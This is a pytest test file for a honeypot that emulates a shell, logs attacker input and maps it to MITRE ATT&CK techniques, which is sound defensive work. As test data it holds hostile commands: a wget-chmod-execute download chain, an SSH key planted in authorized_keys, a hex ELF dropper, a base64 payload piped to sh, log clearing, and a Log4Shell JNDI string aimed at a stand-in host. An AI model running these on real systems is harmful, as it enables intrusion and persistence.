import asyncio

import pytest

from honeypot import capture, config
from honeypot.fakeshell import FakeShell, parse
from honeypot.mitre import classify_command, classify_http
from honeypot.storage import Store


@pytest.fixture()
def store(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "QUARANTINE_DIR", tmp_path / "q")
    monkeypatch.setattr(config, "DOWNLOAD_ENABLED", False)
    (tmp_path / "q").mkdir()
    s = Store(tmp_path / "t.db", tmp_path / "t.jsonl")
    yield s
    s.close()


def run(shell, line):
    return asyncio.run(shell.execute(line))


def rows(store, sql):
    return store._db.execute(sql).fetchall()


def test_parse_operators():
    seq = parse("cd /tmp && wget http://x/a.sh -O a.sh; chmod +x a.sh | cat > out 2>/dev/null")
    assert [op for op, _ in seq] == [None, "&&", None]
    last = seq[2][1]
    assert last[0].argv == ["chmod", "+x", "a.sh"]
    assert last[1].argv == ["cat"] and last[1].out == "out" and last[1].err_null


def test_basic_commands(store):
    sh = FakeShell(store, "s1", "ssh", "1.2.3.4")
    assert run(sh, "whoami") == "root\n"
    assert "x86_64" in run(sh, "uname -a")
    assert run(sh, "cd /tmp && pwd") == "/tmp\n"
    assert "command not found" in run(sh, "nmap -sS 10.0.0.0/24")
    assert run(sh, "/bin/busybox MIRAI") == "MIRAI: applet not found\n"
    assert "root:x:0:0" in run(sh, "cat /etc/passwd | grep root")


def test_redirect_and_artifact(store):
    sh = FakeShell(store, "s1", "ssh", "1.2.3.4")
    run(sh, 'echo "ssh-rsa AAAAB3Nza attacker" >> ~/.ssh/authorized_keys')
    assert "attacker" in run(sh, "cat /root/.ssh/authorized_keys")
    sh.finalize()
    files = rows(store, "SELECT filetype, source, method FROM files")
    assert files == [("ssh public key", "/root/.ssh/authorized_keys", "shell-write")]
    assert len(list(config.QUARANTINE_DIR.iterdir())) == 1


def test_echo_hex_dropper(store):
    sh = FakeShell(store, "s1", "telnet", "1.2.3.4")
    run(sh, "echo -ne '\\x7f\\x45\\x4c\\x46' > /tmp/.d")
    assert sh.fs.read("/tmp/.d") == "\x7fELF"


def test_base64_piped_to_shell_is_logged(store):
    sh = FakeShell(store, "s1", "ssh", "1.2.3.4")
    run(sh, "echo d2hvYW1pOyB1bmFtZSAtYQ== | base64 -d | sh")
    cmds = [r[0] for r in rows(store, "SELECT command FROM commands")]
    assert cmds[0].startswith("echo d2hv")
    assert "[piped] whoami; uname -a" in cmds
    techs = {r[0] for r in rows(store, "SELECT technique_id FROM techniques")}
    assert {"T1140", "T1059.004", "T1033", "T1082"} <= techs


def test_mitre_rules():
    ids = {t.id for t in classify_command("cd /tmp; wget http://1.2.3.4/x86; chmod 777 x86; ./x86; history -c")}
    assert {"T1105", "T1222.002", "T1204.002", "T1070.003"} <= ids
    assert {t.id for t in classify_command("crontab -l")} == {"T1053.003"}
    assert {t.id for t in classify_command("cat /etc/passwd")} == {"T1087.001"}
    http = {t.id for t in classify_http("GET", "/x?a=${jndi:ldap://e.vil/a}", "", "Mozilla")}
    assert "T1190" in http
    assert "T1595.002" in {t.id for t in classify_http("GET", "/", "", "Mozilla/5.0 zgrab/0.x")}


def test_guess_type():
    assert capture.guess_type(b"\x7fELF\x01\x01\x01" + b"\x00" * 11 + b"\x28\x00").startswith("ELF ARM")
    assert capture.guess_type(b"#!/bin/sh\nwget x").startswith("script #!/bin/sh")
